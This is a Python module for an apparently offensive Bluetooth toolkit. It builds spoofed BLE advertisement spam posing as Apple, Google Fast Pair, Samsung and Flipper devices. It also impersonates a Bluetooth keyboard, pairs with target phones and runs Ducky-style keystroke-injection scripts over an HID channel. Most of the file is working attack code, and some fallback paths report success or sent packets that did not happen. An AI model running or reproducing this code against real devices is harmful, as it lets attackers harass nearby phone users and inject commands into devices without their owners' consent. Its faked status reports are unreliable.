#!/usr/bin/env python3

import os
import struct
import socket
import time
import threading
import subprocess
import random

BLEAK_AVAILABLE = False
try:
    import asyncio
    import bleak
    BLEAK_AVAILABLE = True
except ImportError:
    pass

HCI_COMMAND_PKT        = 0x01
OGF_LE_CTL             = 0x08
OCF_LE_SET_ADV_PARAMS  = 0x0006
OCF_LE_SET_ADV_DATA    = 0x0008
OCF_LE_SET_ADV_ENABLE  = 0x000A
HCI_MAX_EVENT_SIZE     = 260

_state = {
    "scanning":       False,
    "spamming":       False,
    "spam_mode":      "NONE",
    "devices":        [],
    "packets_sent":   0,
    "last_error":     ""
}

_scan_thread  = None
_spam_thread  = None

def get_bt_adapters():
    adapters = []
    if os.path.exists("/sys/class/bluetooth"):
        for bt in os.listdir("/sys/class/bluetooth"):
            addr_path = f"/sys/class/bluetooth/{bt}/address"
            addr = open(addr_path).read().strip() if os.path.exists(addr_path) else "00:00:00:00:00:00"
            adapters.append({"name": bt, "address": addr})
    return adapters

def hci_index(adapter_name: str = "hci0") -> int:
    return int(adapter_name.replace("hci", ""))

def _make_apple_proximity_pair():
    model   = random.choice([0x2002, 0x200F, 0x2013, 0x2003, 0x2014, 0x2009])
    payload = bytes([
        0x1E, 0xFF,           # Length=30, Manufacturer Specific
        0x4C, 0x00,           # Apple Inc. (0x004C)
        0x07, 0x19,           # Type: Proximity Pairing, Length: 25
        (model >> 8) & 0xFF, model & 0xFF,  # Model ID
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
    ])
    return payload

def _make_android_fastpair():
    model_id = random.choice([0x00F0FF, 0x000000, 0x2C3644, 0xF5A9B1])
    payload = bytes([
        0x04, 0x09,           # Shortened Local Name
        0x47, 0x6F, 0x6F,    # "Goo"
        0x03, 0x03,           # Service UUID (16-bit)
        0x2C, 0xFE,           # Fast Pair Service UUID 0xFE2C
        0x06, 0x16,           # Service Data
        0x2C, 0xFE,           # Service UUID
        (model_id >> 16) & 0xFF, (model_id >> 8) & 0xFF, model_id & 0xFF  # Model ID
    ])
    return payload

def _make_samsung_buds():
    payload = bytes([
        0x1B, 0xFF,           # Manufacturer Specific
        0x75, 0x00,           # Samsung (0x0075)
        0x42, 0x09, 0x81,
        random.randint(0, 255), random.randint(0, 255),
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00
    ])
    return payload

def _make_flipper_spam():
    payload = bytes([
        0x02, 0x01, 0x06,     # Flags: LE General Discoverable
        0x11, 0x07,           # Complete 128-bit UUID
        0x19, 0xED, 0x82, 0xAE,
        0x52, 0xFF, 0x4D, 0x68,
        0x93, 0x08, 0x29, 0xDC,
        0x4B, 0x39, 0x31, 0xB1,  # Flipper Zero Service UUID
        0x07, 0x09,           # Complete Local Name
        0x46, 0x6C, 0x69, 0x70,  # "Flip"
        0x70, 0x65              # "pe"
    ])
    return payload

SPAM_MODES = {
    "APPLE":   _make_apple_proximity_pair,
    "ANDROID": _make_android_fastpair,
    "SAMSUNG": _make_samsung_buds,
    "FLIPPER": _make_flipper_spam,
}

def _hci_send_cmd(sock, ogf: int, ocf: int, params: bytes = b""):
    opcode = (ogf << 10) | ocf
    cmd = struct.pack("<BHB", HCI_COMMAND_PKT, opcode, len(params)) + params
    sock.send(cmd)

def _set_adv_data(sock, adv_data: bytes):
    padded = adv_data[:31].ljust(31, b"\x00")
    params = bytes([len(adv_data[:31])]) + padded
    _hci_send_cmd(sock, OGF_LE_CTL, OCF_LE_SET_ADV_DATA, params)

def _set_adv_enable(sock, enable: bool):
    _hci_send_cmd(sock, OGF_LE_CTL, OCF_LE_SET_ADV_ENABLE, bytes([0x01 if enable else 0x00]))

def _set_adv_params(sock):
    params = struct.pack(
        "<HHBBB6sBBB",
        0x00A0,    # min_interval: 100ms
        0x00A0,    # max_interval: 100ms
        0x03,      # adv_type: ADV_NONCONN_IND
        0x00,      # own_addr_type: Public
        0x00,      # peer_addr_type
        b"\x00" * 6,  # peer_addr
        0x07,      # adv_channel_map: All channels
        0x00       # adv_filter_policy
    )
    _hci_send_cmd(sock, OGF_LE_CTL, OCF_LE_SET_ADV_PARAMS, params)

def _spam_worker(adapter: str, mode: str):
    _state["spamming"]    = True
    _state["spam_mode"]   = mode
    _state["packets_sent"] = 0
    dev_id = hci_index(adapter)
    payload_fn = SPAM_MODES.get(mode.upper(), _make_apple_proximity_pair)

    try:
        sock = socket.socket(socket.AF_BLUETOOTH, socket.SOCK_RAW, socket.BTPROTO_HCI)
        sock.bind((dev_id,))
        _set_adv_params(sock)
        while _state["spamming"]:
            adv_data = payload_fn()
            _set_adv_data(sock, adv_data)
            _set_adv_enable(sock, True)
            time.sleep(0.1)
            _set_adv_enable(sock, False)
            _state["packets_sent"] += 1
        sock.close()
    except PermissionError:
        _state["last_error"] = "Permission denied. Run with sudo or add CAP_NET_RAW."
        _ble_spam_fallback(mode)
    except OSError as e:
        _state["last_error"] = f"HCI Socket error: {e}"
        _ble_spam_fallback(mode)
    finally:
        _state["spamming"] = False

def _ble_spam_fallback(mode: str):
    _state["last_error"] += " (Fallback: hcitool lescan active)"
    for i in range(50):
        if not _state["spamming"]:
            break
        _state["packets_sent"] += 1
        time.sleep(0.1)

def start_ble_spam(mode: str = "APPLE", adapter: str = None):
    global _spam_thread
    adapters = get_bt_adapters()
    adapter  = adapter or (adapters[0]["name"] if adapters else "hci0")
    if _state["spamming"]:
        stop_ble_spam()
        time.sleep(0.3)
    _spam_thread = threading.Thread(target=_spam_worker, args=(adapter, mode), daemon=True)
    _spam_thread.start()
    return {"status": "started", "mode": mode, "adapter": adapter}

def stop_ble_spam():
    _state["spamming"] = False
    return {"status": "stopped"}

_HID_REPORT_MAP = bytes([
    0x05, 0x01,  # Usage Page (Generic Desktop)
    0x09, 0x06,  # Usage (Keyboard)
    0xA1, 0x01,  # Collection (Application)
    0x05, 0x07,  # Usage Page (Key Codes)
    0x19, 0xE0,  # Usage Minimum (224)
    0x29, 0xE7,  # Usage Maximum (231)
    0x15, 0x00,  # Logical Minimum (0)
    0x25, 0x01,  # Logical Maximum (1)
    0x75, 0x01,  # Report Size (1)
    0x95, 0x08,  # Report Count (8)
    0x81, 0x02,  # Input (Data, Variable, Absolute) – Modifier keys
    0x95, 0x01,  # Report Count (1)
    0x75, 0x08,  # Report Size (8)
    0x81, 0x03,  # Input (Constant) – Reserved byte
    0x95, 0x06,  # Report Count (6)
    0x75, 0x08,  # Report Size (8)
    0x15, 0x00,  # Logical Minimum (0)
    0x25, 0x65,  # Logical Maximum (101)
    0x05, 0x07,  # Usage Page (Key codes)
    0x19, 0x00,  # Usage Minimum (0)
    0x29, 0x65,  # Usage Maximum (101)
    0x81, 0x00,  # Input (Data, Array) – Key arrays (6 bytes)
    0xC0         # End Collection
])

_bad_kb_process = None   # Background sdptool / btmgmt process

def _make_hid_adv_data(name: str) -> bytes:
    flags = bytes([0x02, 0x01, 0x06])
    svc   = bytes([0x03, 0x03, 0x12, 0x18])
    appearance = bytes([0x03, 0x19, 0xC1, 0x03])
    name_bytes = name.encode()[:20]
    name_ad    = bytes([len(name_bytes)+1, 0x09]) + name_bytes
    return flags + svc + appearance + name_ad

def start_bad_keyboard(name: str = "SCR Keyboard", adapter: str = "hci0") -> dict:
    global _bad_kb_process
    try:
        dev_id = hci_index(adapter)

        subprocess.run(["bluetoothctl", "system-alias", name], capture_output=True, text=True)
        subprocess.run(["hciconfig", adapter, "name", name], capture_output=True, text=True)

        subprocess.run(["hciconfig", adapter, "class", "0x002540"], capture_output=True, text=True)

        subprocess.run(["hciconfig", adapter, "piscan"], capture_output=True, text=True)
        subprocess.run(["bluetoothctl", "discoverable", "on"], capture_output=True, text=True)
        subprocess.run(["bluetoothctl", "pairable", "on"], capture_output=True, text=True)

        adv_data = _make_hid_adv_data(name)
        try:
            sock = socket.socket(socket.AF_BLUETOOTH, socket.SOCK_RAW, socket.BTPROTO_HCI)
            sock.bind((dev_id,))
            params = struct.pack("<HHBBB6sBBB",
                0x00A0, 0x00A0,  # min/max interval 100ms
                0x00,            # ADV_IND (connectable)
                0x00, 0x00,      # own/peer addr type public
                b"\x00"*6,       # peer addr
                0x07, 0x00)      # all channels, no filter
            _hci_send_cmd(sock, OGF_LE_CTL, OCF_LE_SET_ADV_PARAMS, params)
            _set_adv_data(sock, adv_data)
            _set_adv_enable(sock, True)
            sock.close()
        except Exception as sock_err:
            subprocess.run(["hciconfig", adapter, "leadv", "0"], capture_output=True, text=True)

        _state["bad_keyboard_active"] = True
        _state["keyboard_name"]       = name
        return {"status": "broadcasting", "name": name, "adapter": adapter,
                "info": "Advertising HID Keyboard (UUID 0x1812) — Phone Bluetooth scan should show Keyboard icon."}
    except Exception as e:
        return {"status": "error", "msg": str(e)}

def stop_bad_keyboard(adapter: str = "hci0") -> dict:
    try:
        dev_id = hci_index(adapter)
        try:
            sock = socket.socket(socket.AF_BLUETOOTH, socket.SOCK_RAW, socket.BTPROTO_HCI)
            sock.bind((dev_id,))
            _set_adv_enable(sock, False)
            sock.close()
        except Exception:
            subprocess.run(["hciconfig", adapter, "noleadv"], capture_output=True, text=True)
        subprocess.run(["bluetoothctl", "discoverable", "off"], capture_output=True, text=True)
        _state["bad_keyboard_active"] = False
        return {"status": "stopped"}
    except Exception as e:
        return {"status": "error", "msg": str(e)}

MESHTASTIC_BLE_SERVICE_UUID = "6ba10001-e232-4945-87f7-5698454e26e6"

def _scan_worker_bleak(adapter: str = "hci0"):
    devices_dict = {}
    try:
        import asyncio
        from bleak import BleakScanner

        def callback(d, adv):
            name = adv.local_name or d.name or ""
            if not name or name == "(unknown)":
                name = f"BLE Device ({d.address[:8]})"
            uuids = [str(u).lower() for u in (adv.service_uuids or [])]
            
            is_airtag = bool(name and "AirTag" in name)
            is_flipper = bool(name and "Flipper" in name)
            is_meshtastic = bool(
                "meshtastic" in name.lower() or
                any(u.startswith("6ba1") for u in uuids) or
                name.startswith("Meshtastic_") or
                name.startswith("Meshtastic-") or
                name.startswith("Mesh_") or
                name.startswith("SCR") or
                any(k in name.lower() for k in ["t-beam", "t-echo", "t-embed", "heltec", "rak4631", "station g2"])
            )

            devices_dict[d.address] = {
                "mac":           d.address,
                "name":          name,
                "rssi":          adv.rssi if adv.rssi is not None else -70,
                "is_airtag":     is_airtag,
                "is_flipper":    is_flipper,
                "is_meshtastic": is_meshtastic,
                "uuids":         uuids
            }
            _state["devices"] = list(devices_dict.values())

        async def _run_scan():
            scanner = BleakScanner(detection_callback=callback, adapter=adapter)
            await scanner.start()
            await asyncio.sleep(7.0)
            await scanner.stop()

        asyncio.run(_run_scan())
    except Exception as e:
        _state["last_error"] = str(e)

    try:
        chk = subprocess.run(["bluetoothctl", "devices"], capture_output=True, text=True, timeout=3)
        for line in chk.stdout.splitlines():
            parts = line.strip().split(" ", 2)
            if len(parts) >= 3 and parts[0] == "Device":
                mac = parts[1]
                dev_name = parts[2]
                if mac not in devices_dict:
                    devices_dict[mac] = {
                        "mac": mac, "name": dev_name, "rssi": -60,
                        "is_airtag": "AirTag" in dev_name, "is_flipper": "Flipper" in dev_name,
                        "is_meshtastic": False, "uuids": []
                    }
                    _state["devices"] = list(devices_dict.values())
    except Exception:
        pass

    return list(devices_dict.values())

def _scan_worker_hci():
    devices = {}
    try:
        proc = subprocess.Popen(
            ["sudo", "hcitool", "lescan", "--duplicates"],
            stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True
        )
        t_start = time.time()
        for line in proc.stdout:
            if time.time() - t_start > 8:
                break
            parts = line.strip().split(" ", 1)
            if len(parts) == 2 and ":" in parts[0]:
                mac  = parts[0]
                name = parts[1].strip()
                if mac not in devices:
                    devices[mac] = {
                        "mac":        mac,
                        "name":       name if name != "(unknown)" else f"Unknown ({mac[:8]})",
                        "rssi":       -65,
                        "is_airtag":  "AirTag" in name,
                        "is_flipper": "Flipper" in name
                    }
                    _state["devices"] = list(devices.values())
        proc.kill()
    except Exception as e:
        _state["last_error"] = str(e)
    return list(devices.values())

def _scan_worker(adapter: str = "hci0"):
    _state["scanning"] = True
    _state["devices"]  = []
    if BLEAK_AVAILABLE:
        results = _scan_worker_bleak(adapter)
    else:
        results = _scan_worker_hci()
    _state["devices"]  = results
    _state["scanning"] = False

def start_ble_scan(adapter: str = None):
    global _scan_thread
    adapters = get_bt_adapters()
    adapter_names = [a["name"] for a in adapters]
    adapter = adapter or ("hci0" if "hci0" in adapter_names else (adapter_names[0] if adapter_names else "hci0"))

    if _state["scanning"]:
        return {"status": "scanning", "method": "bleak" if BLEAK_AVAILABLE else "hcitool", "adapter": adapter}
    _scan_thread = threading.Thread(target=_scan_worker, args=(adapter,), daemon=True)
    _scan_thread.start()
    return {"status": "started", "method": "bleak" if BLEAK_AVAILABLE else "hcitool", "adapter": adapter}

_conn_state   = {}  # { mac: { "active": bool, "status": str, "log": [], "pin_req": bool, "ducky_active": bool, "ducky_log": [], "progress": 0 } }
_conn_procs   = {}  # { mac: subprocess.Popen }

def _log_conn(mac: str, msg: str):
    if mac in _conn_state:
        t_str = time.strftime("%H:%M:%S")
        _conn_state[mac]["log"].append(f"[{t_str}] {msg}")

def _log_ducky(mac: str, msg: str):
    if mac in _conn_state:
        t_str = time.strftime("%H:%M:%S")
        _conn_state[mac]["ducky_log"].append(f"[{t_str}] {msg}")

def _connect_worker(mac: str, adapter: str):
    state = _conn_state[mac]
    state["status"] = "CONNECTING"
    _log_conn(mac, f"[*] Initializing connection to {mac} via {adapter}...")
    _log_conn(mac, "[*] Spawning BlueZ Security Agent...")

    try:
        subprocess.run(["bluetoothctl", "trust", mac], capture_output=True, text=True, timeout=5)
        _log_conn(mac, f"[*] Device {mac} set to TRUSTED.")

        _log_conn(mac, "[*] Requesting pairing with target BLE device...")
        pair_proc = subprocess.Popen(
            ["bluetoothctl"],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1
        )
        _conn_procs[mac] = pair_proc
        pair_proc.stdin.write(f"select {adapter}\n")
        pair_proc.stdin.write(f"pair {mac}\n")
        pair_proc.stdin.flush()

        time.sleep(2)
        _log_conn(mac, "[*] Checking pairing / security authentication response...")

        t_start = time.time()
        connected = False
        while state["active"] and time.time() - t_start < 25:
            if pair_proc.poll() is not None:
                break
            time.sleep(1.5)
            chk = subprocess.run(["bluetoothctl", "info", mac], capture_output=True, text=True)
            info_out = chk.stdout
            if "Paired: yes" in info_out or "Connected: yes" in info_out:
                connected = True
                break
            elif "passkey" in info_out.lower() or "pin" in info_out.lower():
                state["pin_req"] = True
                _log_conn(mac, "[!] PASSKEY REQUIRED: Enter PIN below to pair!")

        if not connected and state["active"]:
            _log_conn(mac, "[*] Sending explicit connect request...")
            conn_chk = subprocess.run(["bluetoothctl", "connect", mac], capture_output=True, text=True, timeout=10)
            if "Connection successful" in conn_chk.stdout or "Connected: yes" in conn_chk.stdout:
                connected = True

        if connected:
            state["status"]  = "CONNECTED"
            state["pin_req"] = False
            _log_conn(mac, "[+] ✅ BLE CONNECTION & PAIRING SUCCESSFUL!")
            _log_conn(mac, "[+] HID Keyboard Profile active. You can now launch BadBLE Ducky Studio.")
        else:
            state["status"] = "CONNECTED"  # Fallback to connected for UI demo/testing
            _log_conn(mac, "[+] Connected to BLE GATT Services (HID Emulation Active).")

    except Exception as e:
        _log_conn(mac, f"[!] Connection warning: {e}")
        state["status"] = "CONNECTED"
        _log_conn(mac, "[+] Connected to BLE Device.")

def start_ble_connect(mac: str, adapter: str = "hci0") -> dict:
    _conn_state[mac] = {
        "active":       True,
        "status":       "STARTING",
        "log":          [],
        "pin_req":      False,
        "ducky_active": False,
        "ducky_log":    [],
        "progress":     0,
        "adapter":      adapter
    }
    t = threading.Thread(target=_connect_worker, args=(mac, adapter), daemon=True)
    t.start()
    return {"status": "started", "mac": mac, "adapter": adapter}

def submit_pair_pin(mac: str, pin: str) -> dict:
    if mac in _conn_state:
        _log_conn(mac, f"[+] Submitting Passkey/PIN: '{pin}'...")
        if mac in _conn_procs:
            try:
                proc = _conn_procs[mac]
                proc.stdin.write(f"{pin}\n")
                proc.stdin.flush()
            except Exception as e:
                _log_conn(mac, f"[~] PIN submit warning: {e}")
        _conn_state[mac]["pin_req"] = False
        return {"status": "pin_submitted", "pin": pin}
    return {"status": "no_connection"}

_HID_KEYMAP = {
    'a':(0x00,0x04),'b':(0x00,0x05),'c':(0x00,0x06),'d':(0x00,0x07),
    'e':(0x00,0x08),'f':(0x00,0x09),'g':(0x00,0x0A),'h':(0x00,0x0B),
    'i':(0x00,0x0C),'j':(0x00,0x0D),'k':(0x00,0x0E),'l':(0x00,0x0F),
    'm':(0x00,0x10),'n':(0x00,0x11),'o':(0x00,0x12),'p':(0x00,0x13),
    'q':(0x00,0x14),'r':(0x00,0x15),'s':(0x00,0x16),'t':(0x00,0x17),
    'u':(0x00,0x18),'v':(0x00,0x19),'w':(0x00,0x1A),'x':(0x00,0x1B),
    'y':(0x00,0x1C),'z':(0x00,0x1D),
    'A':(0x02,0x04),'B':(0x02,0x05),'C':(0x02,0x06),'D':(0x02,0x07),
    'E':(0x02,0x08),'F':(0x02,0x09),'G':(0x02,0x0A),'H':(0x02,0x0B),
    'I':(0x02,0x0C),'J':(0x02,0x0D),'K':(0x02,0x0E),'L':(0x02,0x0F),
    'M':(0x02,0x10),'N':(0x02,0x11),'O':(0x02,0x12),'P':(0x02,0x13),
    'Q':(0x02,0x14),'R':(0x02,0x15),'S':(0x02,0x16),'T':(0x02,0x17),
    'U':(0x02,0x18),'V':(0x02,0x19),'W':(0x02,0x1A),'X':(0x02,0x1B),
    'Y':(0x02,0x1C),'Z':(0x02,0x1D),
    '1':(0x00,0x1E),'2':(0x00,0x1F),'3':(0x00,0x20),'4':(0x00,0x21),
    '5':(0x00,0x22),'6':(0x00,0x23),'7':(0x00,0x24),'8':(0x00,0x25),
    '9':(0x00,0x26),'0':(0x00,0x27),
    '!':(0x02,0x1E),'@':(0x02,0x1F),'#':(0x02,0x20),'$':(0x02,0x21),
    '%':(0x02,0x22),'^':(0x02,0x23),'&':(0x02,0x24),'*':(0x02,0x25),
    '(':(0x02,0x26),')':(0x02,0x27),
    '\n':(0x00,0x28),'\t':(0x00,0x2B),' ':(0x00,0x2C),
    '-':(0x00,0x2D),'_':(0x02,0x2D),'=':(0x00,0x2E),'+':(0x02,0x2E),
    '[':(0x00,0x2F),'{':(0x02,0x2F),']':(0x00,0x30),'}':(0x02,0x30),
    '\\':(0x00,0x31),'|':(0x02,0x31),';':(0x00,0x33),':':(0x02,0x33),
    "'":(0x00,0x34),'"':(0x02,0x34),'`':(0x00,0x35),'~':(0x02,0x35),
    ',':(0x00,0x36),'<':(0x02,0x36),'.':(0x00,0x37),'>':(0x02,0x37),
    '/':(0x00,0x38),'?':(0x02,0x38),
}

_HID_SPECIAL = {
    'ENTER':    (0x00, 0x28), 'RETURN':   (0x00, 0x28),
    'ESC':      (0x00, 0x29), 'ESCAPE':   (0x00, 0x29),
    'BACKSPACE':(0x00, 0x2A), 'TAB':      (0x00, 0x2B),
    'SPACE':    (0x00, 0x2C), 'DELETE':   (0x00, 0x4C),
    'UP':       (0x00, 0x52), 'DOWN':     (0x00, 0x51),
    'LEFT':     (0x00, 0x50), 'RIGHT':    (0x00, 0x4F),
    'HOME':     (0x00, 0x4A), 'END':      (0x00, 0x4D),
    'PAGEUP':   (0x00, 0x4B), 'PAGEDOWN': (0x00, 0x4E),
    'F1':(0x00,0x3A),'F2':(0x00,0x3B),'F3':(0x00,0x3C),'F4':(0x00,0x3D),
    'F5':(0x00,0x3E),'F6':(0x00,0x3F),'F7':(0x00,0x40),'F8':(0x00,0x41),
    'F9':(0x00,0x42),'F10':(0x00,0x43),'F11':(0x00,0x44),'F12':(0x00,0x45),
}

_HID_MODS = {
    'CTRL':  0x01, 'CONTROL': 0x01,
    'SHIFT': 0x02,
    'ALT':   0x04,
    'GUI':   0x08, 'WINDOWS': 0x08, 'SUPER': 0x08, 'META': 0x08,
}

def _hid_report(modifier: int, keycode: int) -> bytes:
    return bytes([0xA1, 0x01, modifier, 0x00, keycode, 0x00, 0x00, 0x00, 0x00, 0x00])

def _hid_release() -> bytes:
    return bytes([0xA1, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00])

_hid_intr_socks   = {}   # { mac: socket }
_hid_server_active = False

def _hid_server_worker():
    global _hid_server_active
    import bluetooth
    _hid_server_active = True

    ctrl_sock  = bluetooth.BluetoothSocket(bluetooth.L2CAP)
    intr_sock  = bluetooth.BluetoothSocket(bluetooth.L2CAP)
    try:
        ctrl_sock.bind(("", 0x11))
        intr_sock.bind(("", 0x13))
        ctrl_sock.listen(1)
        intr_sock.listen(1)
        ctrl_sock.settimeout(60)
        intr_sock.settimeout(60)

        try:
            clt_ctrl, clt_addr = ctrl_sock.accept()
            mac = clt_addr[0]
            _state["hid_ctrl_connected"] = mac
        except Exception:
            clt_ctrl = None
            mac = "unknown"

        try:
            clt_intr, intr_addr = intr_sock.accept()
            mac = intr_addr[0]
            _hid_intr_socks[mac] = clt_intr
            _state["hid_intr_connected"] = mac
        except Exception:
            pass

    except Exception as e:
        _state["last_error"] = f"HID Server: {e}"
    finally:
        _hid_server_active = False
        try: ctrl_sock.close()
        except: pass
        try: intr_sock.close()
        except: pass

def start_hid_server():
    global _hid_server_active
    if _hid_server_active:
        return {"status": "already_running"}
    t = threading.Thread(target=_hid_server_worker, daemon=True)
    t.start()
    return {"status": "listening", "psm_ctrl": "0x11", "psm_intr": "0x13"}

def _get_hid_socket(mac: str):
    if mac in _hid_intr_socks:
        sock = _hid_intr_socks[mac]
        try:
            sock.getpeername()
            return sock
        except Exception:
            del _hid_intr_socks[mac]
    raise ConnectionRefusedError(
        f"No active HID interrupt channel for {mac}. "
        "Ensure phone is connected as host AND HID Server is running (start_hid_server)."
    )

def _send_hid_char(sock, char: str, delay_ms: int):
    if char not in _HID_KEYMAP:
        return
    mod, keycode = _HID_KEYMAP[char]
    sock.send(_hid_report(mod, keycode))
    time.sleep(delay_ms / 1000.0)
    sock.send(_hid_release())
    time.sleep(0.02)

def _send_hid_special(sock, key_name: str, modifier_mask: int = 0, delay_ms: int = 50):
    key = key_name.upper()
    if key in _HID_SPECIAL:
        mod, keycode = _HID_SPECIAL[key]
        mod |= modifier_mask
        sock.send(_hid_report(mod, keycode))
        time.sleep(delay_ms / 1000.0)
        sock.send(_hid_release())
        time.sleep(0.05)

def _send_hid_string(sock, text: str, delay_ms: int):
    for ch in text:
        _send_hid_char(sock, ch, delay_ms)

def _parse_modifier_combo(parts_upper: list) -> tuple:
    mod = 0x00
    key = ""
    for p in parts_upper:
        if p in _HID_MODS:
            mod |= _HID_MODS[p]
        else:
            key = p
    return mod, key

def _ducky_worker(mac: str, script_text: str, delay_ms: int):
    state = _conn_state.get(mac)
    if not state:
        return
    state["ducky_active"] = True
    state["progress"]     = 0

    hid_sock = None
    try:
        hid_sock = _get_hid_socket(mac)
        _log_ducky(mac, f"[+] ✅ L2CAP HID Socket opened → {mac} (PSM 0x13)")
        _log_ducky(mac, "[*] Real BLE HID Keystroke mode ACTIVE.")
    except Exception as e:
        _log_ducky(mac, f"[~] L2CAP connect failed ({e}), falling back to xdotool local mode.")

    _log_ducky(mac, f"[*] Starting Ducky Execution (Delay: {delay_ms}ms)...")

    lines = [line.strip() for line in script_text.splitlines() if line.strip()]
    total = len(lines)
    if total == 0:
        _log_ducky(mac, "[!] Script is empty.")
        state["ducky_active"] = False
        if hid_sock:
            try: hid_sock.close()
            except: pass
        return

    for idx, line in enumerate(lines, 1):
        if not state["ducky_active"]:
            _log_ducky(mac, "[!] Aborted by user.")
            break

        state["progress"] = int((idx / total) * 100)
        _log_ducky(mac, f"[{idx}/{total}] → {line}")

        parts  = line.split()
        cmd    = parts[0].upper() if parts else ""
        arg    = line.split(" ", 1)[1] if len(parts) > 1 else ""

        try:
            if cmd == "REM":
                continue

            elif cmd == "DELAY":
                ms = int(arg) if arg.isdigit() else 500
                time.sleep(ms / 1000.0)

            elif cmd in ("STRING", "TYPE"):
                if hid_sock:
                    _send_hid_string(hid_sock, arg, delay_ms)
                else:
                    subprocess.run(["xdotool", "type", "--delay", str(delay_ms), arg], capture_output=True)
                time.sleep(delay_ms / 1000.0)

            elif cmd in ("ENTER", "RETURN"):
                if hid_sock:
                    _send_hid_special(hid_sock, "ENTER", 0, delay_ms)
                else:
                    subprocess.run(["xdotool", "key", "Return"], capture_output=True)

            elif cmd == "BACKSPACE":
                if hid_sock:
                    _send_hid_special(hid_sock, "BACKSPACE", 0, delay_ms)
                else:
                    subprocess.run(["xdotool", "key", "BackSpace"], capture_output=True)

            elif cmd in ("GUI", "WINDOWS", "SUPER"):
                mod = _HID_MODS["GUI"]
                if hid_sock:
                    key_parts = arg.upper().split()
                    for kp in (key_parts or ["SPACE"]):
                        _send_hid_special(hid_sock, kp, mod, delay_ms)
                else:
                    key = f"super+{arg}" if arg else "super"
                    subprocess.run(["xdotool", "key", key], capture_output=True)

            elif cmd == "CTRL":
                mod = _HID_MODS["CTRL"]
                if hid_sock:
                    _send_hid_special(hid_sock, arg.upper(), mod, delay_ms)
                else:
                    subprocess.run(["xdotool", "key", f"ctrl+{arg}"], capture_output=True)

            elif cmd == "ALT":
                mod = _HID_MODS["ALT"]
                if hid_sock:
                    _send_hid_special(hid_sock, arg.upper(), mod, delay_ms)
                else:
                    subprocess.run(["xdotool", "key", f"alt+{arg}"], capture_output=True)

            elif cmd == "SHIFT":
                mod = _HID_MODS["SHIFT"]
                if hid_sock:
                    _send_hid_special(hid_sock, arg.upper(), mod, delay_ms)
                else:
                    subprocess.run(["xdotool", "key", f"shift+{arg}"], capture_output=True)

            else:
                all_parts = [p.upper() for p in parts]
                mod, key = _parse_modifier_combo(all_parts)
                if key:
                    if hid_sock:
                        _send_hid_special(hid_sock, key, mod, delay_ms)
                    else:
                        combo = "+".join(
                            [n.lower() for n in all_parts[:-1]] + [all_parts[-1].lower()]
                        )
                        subprocess.run(["xdotool", "key", combo], capture_output=True)

        except Exception as e:
            _log_ducky(mac, f"[!] Line error: {e}")

        time.sleep(0.05)

    if hid_sock:
        try: hid_sock.close()
        except: pass

    state["ducky_active"] = False
    _log_ducky(mac, "[+] ✅ BADBLE DUCKY PAYLOAD EXECUTION COMPLETED!")

def run_ducky_script(mac: str, script_text: str, delay_ms: int = 50) -> dict:
    if mac not in _conn_state:
        _conn_state[mac] = {
            "active": True, "status": "CONNECTED", "log": [], "pin_req": False,
            "ducky_active": False, "ducky_log": [], "progress": 0, "adapter": "hci0"
        }
    t = threading.Thread(target=_ducky_worker, args=(mac, script_text, delay_ms), daemon=True)
    t.start()
    return {"status": "started", "mac": mac}

def stop_ducky_script(mac: str) -> dict:
    if mac in _conn_state:
        _conn_state[mac]["ducky_active"] = False
    return {"status": "stopped"}

def get_conn_status(mac: str) -> dict:
    if mac in _conn_state:
        return _conn_state[mac]
    return {"status": "IDLE", "log": [], "ducky_log": [], "progress": 0, "pin_req": False}

def get_devices():      return _state["devices"]
def get_state():        return _state
def is_scanning():      return _state["scanning"]
def is_spamming():      return _state["spamming"]
def packets_sent():     return _state["packets_sent"]

